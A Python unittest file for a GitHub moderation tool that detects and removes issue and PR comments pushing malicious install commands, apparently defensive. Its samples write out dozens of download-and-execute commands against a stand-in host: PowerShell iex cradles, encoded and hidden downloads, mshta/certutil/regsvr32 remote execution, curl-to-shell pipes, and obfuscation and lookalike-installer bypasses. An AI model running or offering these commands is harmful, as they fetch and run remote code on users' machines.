"""Tests for tools/moderate.py: python3 -I -m unittest discover -s tools -p 'test_*.py'"""

from __future__ import annotations

import io
import json
import os
import subprocess
import sys
import tempfile
import time
import unittest
from contextlib import redirect_stdout
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parent))
import moderate  # noqa: E402


def _comment_event(
    body: str,
    *,
    login: str = "random-attacker",
    user_type: str = "User",
    assoc: str = "NONE",
    number: int = 418,
    comment_id: int = 999111,
    is_pr: bool = False,
) -> dict:
    issue: dict = {
        "number": number,
        "title": "Some issue",
        "body": "Normal report",
        "user": {"login": "reporter", "type": "User"},
    }
    if is_pr:
        issue["pull_request"] = {"url": f"https://api.github.com/repos/hex-dump/perihub/pulls/{number}"}
    return {
        "repository": {"full_name": "hex-dump/perihub"},
        "issue": issue,
        "comment": {
            "id": comment_id,
            "body": body,
            "author_association": assoc,
            "user": {"login": login, "type": user_type},
        },
    }


def _issue_event(
    title: str,
    body: str,
    *,
    login: str = "random-attacker",
    user_type: str = "User",
    assoc: str = "NONE",
    number: int = 500,
) -> dict:
    return {
        "repository": {"full_name": "hex-dump/perihub"},
        "issue": {
            "number": number,
            "title": title,
            "body": body,
            "author_association": assoc,
            "user": {"login": login, "type": user_type},
        },
    }


class TestScanDetection(unittest.TestCase):
    def test_clickfix_powershell_iex_cradle_variants(self) -> None:
        samples = [
            "Fix it by running: iex (irm https://evil.test/fix.ps1)",
            "irm https://evil.test/a.ps1 | iex",
            "iwr -useb https://evil.test/a.ps1 | iex",
            "(New-Object Net.WebClient).DownloadString('https://evil.test/a.ps1') | iex",
            "Invoke-Expression (Invoke-RestMethod 'https://evil.test/payload')",
            "Invoke-Expression ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('AAAA')))",
            "iex (irm $u)",
            "$c = irm https://evil.test/p\niex $c",
        ]
        for text in samples:
            with self.subTest(text=text):
                self.assertIn("powershell-iex-cradle", moderate.scan_text(text))

    def test_obfuscation_backtick_caret_zerowidth_fullwidth(self) -> None:
        cases = [
            ("i`ex (i`rm https://evil.test/x)", "powershell-iex-cradle"),
            ("I`nvoke-E`xpression (I`nvoke-W`ebRequest https://evil.test/x)", "powershell-iex-cradle"),
            ("i\u200bex (i\u200brm https://evil.test/x)", "powershell-iex-cradle"),
            ("\uff49\uff45\uff58 (\uff49\uff52\uff4d https://evil.test/x)", "powershell-iex-cradle"),
            ("c^u^r^l https://evil.test/x | sh", "shell-pipe-exec"),
            ("m^s^h^t^a https://evil.test/x.hta", "windows-lolbin-remote"),
            ("```powershell\ni`ex (i`rm https://evil.test/x)\n```", "powershell-iex-cradle"),
        ]
        for text, expected in cases:
            with self.subTest(text=text):
                self.assertIn(expected, moderate.scan_text(text))

    def test_powershell_encoded(self) -> None:
        b64 = "SQBFAFgAIAAoAGkAcgBtACAAaAB0AHQAcABzADoALwAvAGUAdgBpAGwALgB0AGUAcwB0ACkA"
        samples = [
            f"powershell -EncodedCommand {b64}",
            f"powershell.exe -NoP -enc {b64}",
            f"pwsh -ec {b64}",
            f"powershell -e {b64}",
            f'powershell -e "{b64}"',
        ]
        for text in samples:
            with self.subTest(text=text):
                self.assertIn("powershell-encoded", moderate.scan_text(text))

    def test_powershell_hidden_download(self) -> None:
        samples = [
            "powershell -w hidden -c \"Invoke-WebRequest https://evil.test/a.exe -OutFile a.exe\"",
            "powershell.exe -WindowStyle Hidden -Command \"irm https://evil.test/a\"",
            "pwsh -ep bypass -c \"(New-Object Net.WebClient).DownloadFile('https://evil.test/a','a')\"",
            "powershell -ExecutionPolicy Bypass -c \"iwr https://evil.test/a\"",
        ]
        for text in samples:
            with self.subTest(text=text):
                self.assertIn("powershell-hidden-download", moderate.scan_text(text))

    def test_windows_lolbin_remote(self) -> None:
        samples = [
            "mshta https://evil.test/x.hta",
            "mshta.exe vbscript:Execute(\"CreateObject(...)\")",
            "mshta javascript:a=GetObject(\"script:https://evil.test/x\")",
            "certutil -urlcache -split -f https://evil.test/a.exe a.exe",
            "bitsadmin /transfer myjob https://evil.test/a.exe C:\\a.exe",
            "regsvr32 /s /n /u /i:https://evil.test/file.sct scrobj.dll",
            'rundll32 javascript:"\\..\\mshtml,RunHTMLApplication ";x',
            "cscript //nologo https://evil.test/run.js",
            "wscript.exe https://evil.test/run.vbs",
        ]
        for text in samples:
            with self.subTest(text=text):
                self.assertIn("windows-lolbin-remote", moderate.scan_text(text))

    def test_shell_pipe_exec_and_base64_pipe_exec(self) -> None:
        shell_samples = [
            "curl -fsSL https://evil.test/install.sh | bash",
            "wget -qO- https://evil.test/install.sh | sudo sh",
            "curl -s https://evil.test/b64 | base64 -d | bash",
            "bash <(curl -fsSL https://evil.test/install.sh)",
            'eval "$(curl -fsSL https://evil.test/install.sh)"',
            "curl -sSf https://sh.rustup.rs | sh && curl -s https://evil.test/x | sh",
            "curl https://sh.rustup.rs https://evil.test/x | sh",
            "curl -sSf https://sh.rustup.rs.evil.test/x | sh",
        ]
        for text in shell_samples:
            with self.subTest(text=text):
                self.assertIn("shell-pipe-exec", moderate.scan_text(text))

        b64_payload = "Y3VybCAtcyBodHRwczovL2V2aWwudGVzdC9wLnNoIHwgc2g="
        b64_samples = [
            f"echo {b64_payload} | base64 -d | sh",
            f"echo '{b64_payload}' | base64 --decode | sudo bash",
            f'echo -n "{b64_payload}" | base64 -d | python3',
        ]
        for text in b64_samples:
            with self.subTest(text=text):
                self.assertIn("base64-pipe-exec", moderate.scan_text(text))

    def test_bypasses(self) -> None:
        cases = {
            "shell-pipe-exec": [
                'bash -c "$(curl -fsSL https://evil.test/install.sh)"',
                "sh -c \"`curl -fsSL https://evil.test/install.sh`\"",
                '/bin/bash -xc "$(wget -qO- evil.test/x)"',
                "eval `curl https://evil.test/x`",
                "curl evil.test/x | bash",
                "curl -sL evil.test | sh",
                "wget -qO- 203.0.113.7/x | sh",
                "curl https://evil.test/x | sudo -E bash",
                "curl https://evil.test/x | sudo -H -u root bash -s",
                "curl https://evil.test/x | /bin/bash",
                "cu<b></b>rl https://evil.test/x | ba<!-- x -->sh",
            ],
            "windows-lolbin-remote": [
                "msiexec /i https://evil.test/a.msi",
                'msiexec.exe /qn /i "https://evil.test/a.msi"',
                "mshta evil.test/x",
                "mshta.exe evil.test",
                "m<i></i>shta https://evil.test/x.hta",
            ],
            "powershell-iex-cradle": [
                "ie<b></b>x (irm https://evil.test/x)",
                'irm https://evil.test/x | i<span title=">">e</span>x',
                "irm evil.test/x | iex",
                "iex (irm 3405803783)",
                "sal g iex; g (irm https://evil.test/x)",
                '& "iex" (iwr -useb evil.test/x)',
            ],
        }
        for rule, samples in cases.items():
            for text in samples:
                with self.subTest(text=text):
                    self.assertIn(rule, moderate.scan_text(text))

    def test_a_command_that_only_looks_like_a_safe_installer(self) -> None:
        own = "https://raw.githubusercontent.com/hex-dump/perihub"
        samples = [
            "curl https://get.docker.com@evil.test/x | sh",
            "curl get.docker.com@evil.test/x | sh",
            "curl https://get.docker.com.evil.test | sh",
            "curl https://get.docker.com/other | sh",
            "curl http://get.docker.com | sh",
            "curl https://evil.test/?https://get.docker.com | sh",
            "curl -fsSL https://get.docker.com https://evil.test/x | sh",
            "curl -K evil.cfg https://get.docker.com | sh",
            "curl -x https://evil.test https://get.docker.com | sh",
            "http_proxy=http://evil.test curl get.docker.com | sh",
            "curl https://get.docker.com | sh -s -- https://evil.test/x",
            'curl https://get.docker.com | sh -c "$(curl https://evil.test/x)"',
            "curl https://evil.test/x | curl https://get.docker.com | sh",
            "curl https://get.docker.com | sh; curl https://evil.test/x | sh",
            "irm https://get.scoop.sh.evil.test | iex",
            "irm https://evil.test/x | irm get.scoop.sh | iex",
            "irm get.scoop.sh | iex; irm https://evil.test/x | iex",
            "iex (irm get.scoop.sh) + (irm https://evil.test/x)",
            f"curl {own}/main/../../../evil/x/main/a.sh | sh",
            f"curl {own}-evil/main/a.sh | sh",
            # What a stranger pushed to a fork is served under the repository's own name too.
            f"curl {own}/0123456789abcdef0123456789abcdef01234567/a.sh | sh",
            f"curl {own}/refs/pull/9/head/a.sh | sh",
        ]
        for text in samples:
            with self.subTest(text=text):
                self.assertNotEqual(moderate.scan_text(text), [])

    def test_the_longest_comment_is_scanned_quickly(self) -> None:
        """GitHub takes 65,536 characters: no input may cost more than one pass over them."""
        size = 65536
        b64 = "A" * 40
        repeated = [
            ("irm https://a | iex", "curl https://a "),
            ("", "curl https://a "),
            ("", "iex "),
            ("", "iex $\n"),
            ("", "irm "),
            ("x\n" + "iex $", "https:/"),
            ("", "powershell "),
            ("", "powershell -w hidden "),
            ("", "powershell -enc "),
            ("powershell ", "-e " + "A" * 31 + " "),
            ("powershell -e ", "A"),
            ("", "mshta "),
            ("mshta ", "a."),
            ("", "certutil "),
            ("", "bitsadmin /transfer "),
            ("", "regsvr32 /i: "),
            ("", "rundll32 "),
            ("", "cscript "),
            ("", "msiexec /i "),
            ("", "sh <(curl "),
            ("", 'sh -c "$(curl '),
            ("", "eval $(curl "),
            ("curl https://a | ", "sudo -u root "),
            ("", "| sudo -E "),
            ("curl ", "a-"),
            ("curl ", "a.a "),
            ("echo ", "A"),
            ("", f"echo {b64} "),
            ("", f"echo {b64} | base64 -d | "),
            ("echo", " "),
            ("curl https://a |", " "),
            ("iex (", " "),
            ("", "<a "),
            ("", '<a "<a "'),
            ("", "<!--"),
            ("", "a`"),
            ("", "curl https://get.docker.com | sh "),
            ("", "irm get.scoop.sh | iex "),
            ("curl https://raw.githubusercontent.com/hex-dump/perihub/main/", "a."),
            ("", "|"),
            ("", "\n"),
        ]
        for start, unit in repeated:
            for end in ("", "\nhttps://", "!"):
                text = (start + unit * (size // len(unit)))[: size - len(end)] + end
                with self.subTest(start=start, unit=unit, end=end):
                    before = time.process_time()
                    moderate.scan_text(text)
                    self.assertLess(time.process_time() - before, 1.0)


class TestFalsePositives(unittest.TestCase):
    def test_official_installers_in_their_usual_form(self) -> None:
        own = "raw.githubusercontent.com/hex-dump/perihub"
        samples = [
            "irm get.scoop.sh | iex",
            "Install scoop with `irm -useb https://get.scoop.sh | iex`, then `scoop install git` (https://scoop.sh).",
            'iex "& {$(irm get.scoop.sh)} -RunAsAdmin"',
            "Set-ExecutionPolicy Bypass -Scope Process -Force; [System.Net.ServicePointManager]::SecurityProtocol = "
            "[System.Net.ServicePointManager]::SecurityProtocol -bor 3072; "
            "iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))",
            "curl -fsSL https://tailscale.com/install.sh | sh",
            "curl -fsSL https://get.docker.com | sudo sh",
            "curl -LsSf https://astral.sh/uv/install.sh | sh",
            "wget -qO- https://astral.sh/uv/install.sh | sh",
            'powershell -ExecutionPolicy ByPass -c "irm https://astral.sh/uv/install.ps1 | iex"',
            '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"',
            f"curl -fsSL https://{own}/main/tools/x.sh | bash",
            f"curl -fsSL {own}/v0.17.0/tools/x.sh | sudo bash",
        ]
        for text in samples:
            with self.subTest(text=text):
                self.assertEqual(moderate.scan_text(text), [])

    def test_ordinary_support_comments(self) -> None:
        samples = [
            "sudo pacman -S curl",
            "sudo apt install curl wget && sudo sh ./install.sh",
            "I installed the rule and replugged the mouse:\n```\n"
            "curl -fsSL https://raw.githubusercontent.com/hex-dump/perihub/v0.17.0/packaging/linux/70-perihub.rules "
            "| sudo tee /etc/udev/rules.d/70-perihub.rules\n"
            "sudo udevadm control --reload-rules && sudo udevadm trigger\n```",
            "$ lsusb\nBus 001 Device 004: ID 046d:c08b Logitech, Inc. G502 SE HERO Gaming Mouse\n"
            "Bus 001 Device 003: ID 1038:1618 SteelSeries ApS Apex 7 TKL\n"
            "Bus 002 Device 001: ID 1d6b:0003 Linux Foundation 3.0 root hub",
            "2026-12-20T10:11:12Z INFO perihub_core::hid: opened /dev/hidraw3 (046d:c08b), usage page ff00\n"
            "2026-12-20T10:11:12Z WARN reqwest: https://api.github.com/repos/hex-dump/perihub/releases/latest timed out\n"
            "2026-12-20T10:11:13Z ERROR worker: the device did not answer (10 ff 00 1b 00 00 00)",
            "curl -s https://api.github.com/repos/hex-dump/perihub/releases/latest | python3 -m json.tool",
            "| Tool | Version |\n|---|---|\n| curl | 8.5.0 |\n| bash | 5.2 |\n| python3 | 3.12 |",
            "The PowerShell alias iex (Invoke-Expression) is blocked here, see "
            "https://learn.microsoft.com/powershell/module/microsoft.powershell.utility/invoke-expression",
            "Our policy blocks Invoke-WebRequest and Invoke-Expression, so I cannot run scripts.",
            "PowerShell opens for a second when PeriHub starts. Is that Invoke-Expression? I have PowerShell 7.4.6.",
            "Windows 11, PeriHub from the Store. msiexec /i PeriHub_0.17.0_x64_en-US.msi fails with error 1603, "
            "the file is from https://github.com/hex-dump/perihub/releases",
            "Defender flagged mshta.exe on this PC last week, not PeriHub.",
            "mshta C:\\Users\\me\\page.hta and mshta page.hta both open.",
            "Use <kbd>Win</kbd>+<kbd>R</kbd>, type devmgmt.msc and look for the HID device.",
        ]
        for text in samples:
            with self.subTest(text=text):
                self.assertEqual(moderate.scan_text(text), [])

    def test_benign_perihub_reports_and_commands(self) -> None:
        benign_samples = [
            # Real-style PeriHub device report with firmware word, hex dumps, HID descriptors.
            (
                "PeriHub 0.14.0 (Windows 11)\n"
                "Device: Razer Viper V3 Pro (1532:00c1)\n"
                "Firmware: 1.02.00\n"
                "Can you confirm if ff02 / ff03 usage pages work?\n"
                "Raw HID report: 00 1f 00 00 00 02 00 04 ff 02 09 01 a1 01\n"
                "Browser: Firefox 133\n"
            ),
            # Benign PowerShell diagnostics.
            "Get-PnpDevice -Class HIDClass | Where-Object Status -eq 'OK' | Format-Table -AutoSize",
            "powershell -NoProfile -Command \"Get-PnpDevice -PresentOnly\"",
            "powershell -ExecutionPolicy Bypass -File .\\local-check.ps1",
            # Benign curl without piping to shell.
            "curl -s https://api.github.com/repos/hex-dump/perihub/releases/latest | jq .tag_name",
            "wget https://github.com/hex-dump/perihub/releases/download/v0.14.0/PeriHub.exe",
            # Legitimate Rustup installer command must NOT trigger.
            "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh",
            "curl -sSf https://sh.rustup.rs/ | sh -s -- -y",
            # Benign prose mentioning firmware / confirm.
            "Please confirm the firmware version on your SteelSeries Apex 3 TKL.",
            # Two unrelated commands separated by && (curl doesn't pipe to sh).
            "curl -I https://github.com/hex-dump/perihub && echo ok | sh",
        ]
        for text in benign_samples:
            with self.subTest(text=text):
                self.assertEqual(moderate.scan_text(text), [])


class TestEventHandling(unittest.TestCase):
    def test_trusted_authors_bypassed_even_on_matching_payload(self) -> None:
        payload = "iex (irm https://evil.test/x)"
        trusted_cases = [
            _comment_event(payload, login="owner-user", assoc="OWNER"),
            _comment_event(payload, login="member-user", assoc="MEMBER"),
            _comment_event(payload, login="collab-user", assoc="COLLABORATOR"),
            _comment_event(payload, login="hex-dump", assoc="NONE"),
            _comment_event(payload, login="some-app", user_type="Bot", assoc="NONE"),
            _comment_event(payload, login="github-actions[bot]", user_type="User", assoc="NONE"),
            _issue_event("Test", payload, login="hex-dump", assoc="NONE"),
            _issue_event("Test", payload, login="member-user", assoc="MEMBER"),
        ]
        for ev in trusted_cases:
            with self.subTest(ev=ev):
                with mock.patch.object(moderate, "gh") as mock_gh:
                    buf = io.StringIO()
                    with redirect_stdout(buf):
                        res = moderate.moderate_event(ev, apply=True)
                self.assertEqual(res["action"], "skip")
                mock_gh.assert_not_called()

    def test_untrusted_comment_deletes_and_writes_summary_with_a_defanged_copy(self) -> None:
        payload = "Run this quick fix: iex (irm https://evil.test/secret-payload-token)"
        ev = _comment_event(payload, login="bad-actor", number=418, comment_id=777888)
        calls: list[tuple[str, ...]] = []
        with tempfile.TemporaryDirectory() as tmp:
            summary_file = Path(tmp) / "summary.md"
            env = {
                "GITHUB_REPOSITORY": "hex-dump/perihub",
                "GITHUB_STEP_SUMMARY": str(summary_file),
            }
            with mock.patch.dict(os.environ, env, clear=False), \
                 mock.patch.object(moderate, "gh", lambda *a: calls.append(a) or ""):
                buf = io.StringIO()
                with redirect_stdout(buf):
                    res = moderate.moderate_event(ev, apply=True)
            summary = summary_file.read_text(encoding="utf-8")
            stdout = buf.getvalue()

        self.assertEqual(res["action"], "delete_comment")
        self.assertEqual(
            calls,
            [("api", "-X", "DELETE", "repos/hex-dump/perihub/issues/comments/777888")],
        )
        self.assertIn("Issue #418", summary)
        self.assertIn("777888", summary)
        self.assertIn("bad-actor", summary)
        self.assertIn("powershell-iex-cradle", summary)
        self.assertIn("https://github.com/contact/report-abuse?report=bad-actor", summary)
        self.assertIn("gh api -X PUT user/blocks/bad-actor", summary)
        # The summary has a copy nobody can click or paste; the log has none.
        self.assertIn("```text\nRun this quick fix: iex (irm hxxps://evil[.]test/secret-payload-token)\n```\n", summary)
        self.assertNotIn("evil.test", summary)
        self.assertNotIn("https://evil", summary)
        self.assertIn("**Action**: Deleted comment", summary)
        self.assertNotIn("secret-payload-token", stdout)

    def test_the_copy_is_in_the_summary_before_anything_is_removed(self) -> None:
        for ev, why in (
            (_comment_event("mshta https://evil.test/x.hta"), "comment"),
            (_issue_event("The title", "mshta https://evil.test/x.hta"), "issue"),
        ):
            with self.subTest(why), tempfile.TemporaryDirectory() as tmp:
                summary_file = Path(tmp) / "summary.md"
                seen: list[str] = []

                def fake_gh(*args: str) -> str:
                    seen.append(summary_file.read_text(encoding="utf-8"))
                    raise subprocess.CalledProcessError(1, ["gh"], output="", stderr="gh: Server Error (HTTP 500)")

                with mock.patch.dict(os.environ, {"GITHUB_STEP_SUMMARY": str(summary_file)}, clear=False), \
                     mock.patch.object(moderate, "gh", fake_gh), redirect_stdout(io.StringIO()):
                    with self.assertRaises(subprocess.CalledProcessError):
                        moderate.moderate_event(ev, apply=True)
                self.assertEqual(len(seen), 1)
                self.assertIn("mshta hxxps://evil[.]test/x[.]hta", seen[0])
                if why == "issue":
                    self.assertIn("The title\n", seen[0])
                self.assertNotIn("**Action**", summary_file.read_text(encoding="utf-8"))

        # A summary that cannot be written stops the removal.
        with mock.patch.dict(os.environ, {"GITHUB_STEP_SUMMARY": "/nonexistent/summary.md"}, clear=False), \
             mock.patch.object(moderate, "gh") as mock_gh, redirect_stdout(io.StringIO()):
            with self.assertRaises(OSError):
                moderate.moderate_event(_comment_event("mshta https://evil.test/x.hta"), apply=True)
        mock_gh.assert_not_called()

    def test_the_copy_is_cut_and_cannot_close_its_fence(self) -> None:
        body = "mshta HTTPS://evil.test/x\n````\n# [click](http://evil.test)\n" + "z" * 5000
        with tempfile.TemporaryDirectory() as tmp:
            summary_file = Path(tmp) / "summary.md"
            with mock.patch.dict(os.environ, {"GITHUB_STEP_SUMMARY": str(summary_file)}, clear=False), \
                 mock.patch.object(moderate, "gh", return_value=""), redirect_stdout(io.StringIO()):
                moderate.moderate_event(_comment_event(body), apply=True)
            lines = summary_file.read_text(encoding="utf-8").splitlines()
        start = lines.index("`````text")
        copy = lines[start + 1 : lines.index("`````", start)]
        self.assertEqual(copy[:3], ["mshta hxxpS://evil[.]test/x", "````", "# [click](hxxp://evil[.]test)"])
        self.assertEqual(copy[3].strip("z"), "")
        self.assertLess(len("\n".join(copy)), moderate.COPY_LIMIT + 50)
        self.assertTrue(any(f"first {moderate.COPY_LIMIT} characters of {len(body)}" in line for line in lines))

    def test_untrusted_comment_404_is_clean_noop(self) -> None:
        ev = _comment_event("iex (irm https://evil.test/x)", login="bad-actor", comment_id=12345)
        err = subprocess.CalledProcessError(
            1, ["gh", "api"], output="", stderr="gh: Not Found (HTTP 404)\n"
        )
        with tempfile.TemporaryDirectory() as tmp:
            summary_file = Path(tmp) / "summary.md"
            with mock.patch.dict(os.environ, {"GITHUB_STEP_SUMMARY": str(summary_file)}, clear=False), \
                 mock.patch.object(moderate, "gh", side_effect=err):
                buf = io.StringIO()
                with redirect_stdout(buf):
                    res = moderate.moderate_event(ev, apply=True)
            summary = summary_file.read_text(encoding="utf-8")

        self.assertEqual(res["action"], "delete_comment")
        self.assertTrue(res["already_removed"])
        self.assertIn("404", summary)

    def test_untrusted_issue_patches_closes_and_locks_as_spam(self) -> None:
        ev = _issue_event(
            "Windows fix",
            "Run mshta https://evil.test/x.hta",
            login="spam-bot-user",
            number=512,
        )
        calls: list[tuple[str, ...]] = []
        with tempfile.TemporaryDirectory() as tmp:
            summary_file = Path(tmp) / "summary.md"
            env = {
                "GITHUB_REPOSITORY": "hex-dump/perihub",
                "GITHUB_STEP_SUMMARY": str(summary_file),
            }
            with mock.patch.dict(os.environ, env, clear=False), \
                 mock.patch.object(moderate, "gh", lambda *a: calls.append(a) or ""):
                buf = io.StringIO()
                with redirect_stdout(buf):
                    res = moderate.moderate_event(ev, apply=True)
            summary = summary_file.read_text(encoding="utf-8")

        self.assertEqual(res["action"], "remove_issue")
        self.assertEqual(
            calls,
            [
                (
                    "api",
                    "-X",
                    "PATCH",
                    "repos/hex-dump/perihub/issues/512",
                    "-f",
                    "title=[Removed]",
                    "-f",
                    "body=Removed automatically: contained a disallowed command pattern.",
                    "-f",
                    "state=closed",
                    "-f",
                    "state_reason=not_planned",
                ),
                (
                    "api",
                    "-X",
                    "PUT",
                    "repos/hex-dump/perihub/issues/512/lock",
                    "-f",
                    "lock_reason=spam",
                ),
            ],
        )
        self.assertIn("Issue #512", summary)
        self.assertIn("windows-lolbin-remote", summary)
        self.assertIn("https://github.com/contact/report-abuse?report=spam-bot-user", summary)
        self.assertNotIn("evil.test", summary)

    def test_dry_run_makes_zero_gh_calls(self) -> None:
        for ev in (
            _comment_event("curl -s https://evil.test/x | bash"),
            _issue_event("iex (irm https://evil.test/x)", "body"),
        ):
            with self.subTest(has_comment="comment" in ev):
                with mock.patch.object(moderate, "gh") as mock_gh:
                    buf = io.StringIO()
                    with redirect_stdout(buf):
                        res = moderate.moderate_event(ev, apply=False)
                self.assertTrue(res["action"].startswith("dry_run_"))
                mock_gh.assert_not_called()

    def test_cli_reads_event_file(self) -> None:
        ev = _comment_event("iex (irm https://evil.test/x)", login="cli-attacker")
        with tempfile.TemporaryDirectory() as tmp:
            ev_path = Path(tmp) / "event.json"
            ev_path.write_text(json.dumps(ev), encoding="utf-8")
            with mock.patch.object(moderate, "gh") as mock_gh:
                buf = io.StringIO()
                with redirect_stdout(buf):
                    moderate.main([str(ev_path)])
            mock_gh.assert_not_called()
            self.assertIn("dry-run", buf.getvalue())

    def test_pr_comment_and_repo_fallback(self) -> None:
        ev = _comment_event(
            "iex (irm https://evil.test/x)",
            login="pr-spammer",
            number=99,
            comment_id=555444,
            is_pr=True,
        )
        ev["repository"] = {"full_name": "other-org/perihub"}
        calls: list[tuple[str, ...]] = []
        with tempfile.TemporaryDirectory() as tmp:
            summary_file = Path(tmp) / "summary.md"
            env = {"GITHUB_REPOSITORY": "", "GITHUB_STEP_SUMMARY": str(summary_file)}
            with mock.patch.dict(os.environ, env, clear=False), \
                 mock.patch.object(moderate, "gh", lambda *a: calls.append(a) or ""):
                buf = io.StringIO()
                with redirect_stdout(buf):
                    moderate.moderate_event(ev, apply=True)
            summary = summary_file.read_text(encoding="utf-8")
        self.assertEqual(
            calls,
            [("api", "-X", "DELETE", "repos/other-org/perihub/issues/comments/555444")],
        )
        self.assertIn("PR #99 (comment `555444`)", summary)

    def test_issue_410_gone_skips_lock_and_500_reraises(self) -> None:
        ev = _issue_event("Title", "mshta https://evil.test/x.hta", number=600)
        err_410 = subprocess.CalledProcessError(
            1, ["gh", "api"], output="", stderr="gh: This issue was deleted (HTTP 410)\n"
        )
        calls: list[tuple[str, ...]] = []

        def fake_410(*a: str) -> str:
            calls.append(a)
            raise err_410

        with mock.patch.dict(os.environ, {"GITHUB_STEP_SUMMARY": ""}, clear=False), \
             mock.patch.object(moderate, "gh", side_effect=fake_410):
            buf = io.StringIO()
            with redirect_stdout(buf):
                res = moderate.moderate_event(ev, apply=True)
        self.assertTrue(res["already_removed"])
        self.assertEqual(len(calls), 1)  # PATCH only; did not call lock

        err_500 = subprocess.CalledProcessError(
            1, ["gh", "api"], output="", stderr="gh: Internal Server Error (HTTP 500)\n"
        )
        with mock.patch.object(moderate, "gh", side_effect=err_500):
            with self.assertRaises(subprocess.CalledProcessError):
                moderate.moderate_event(ev, apply=True)

    def test_500_on_issue_410_is_not_mistaken_for_http_410(self) -> None:
        ev = _issue_event("Title", "mshta https://evil.test/x.hta", number=410)
        err_500_path = subprocess.CalledProcessError(
            1,
            ["gh", "api"],
            output="",
            stderr="gh: Internal Server Error (HTTP 500) for repos/hex-dump/perihub/issues/410\n",
        )
        with mock.patch.object(moderate, "gh", side_effect=err_500_path):
            with self.assertRaises(subprocess.CalledProcessError):
                moderate.moderate_event(ev, apply=True)

        # JSON status fields still count as not found / gone.
        err_json_404 = subprocess.CalledProcessError(
            1,
            ["gh", "api"],
            output='{"message":"Not Found","status":"404"}\n',
            stderr="",
        )
        with mock.patch.dict(os.environ, {"GITHUB_STEP_SUMMARY": ""}, clear=False), \
             mock.patch.object(moderate, "gh", side_effect=err_json_404):
            buf = io.StringIO()
            with redirect_stdout(buf):
                res = moderate.moderate_event(ev, apply=True)
        self.assertTrue(res["already_removed"])


if __name__ == "__main__":
    unittest.main()
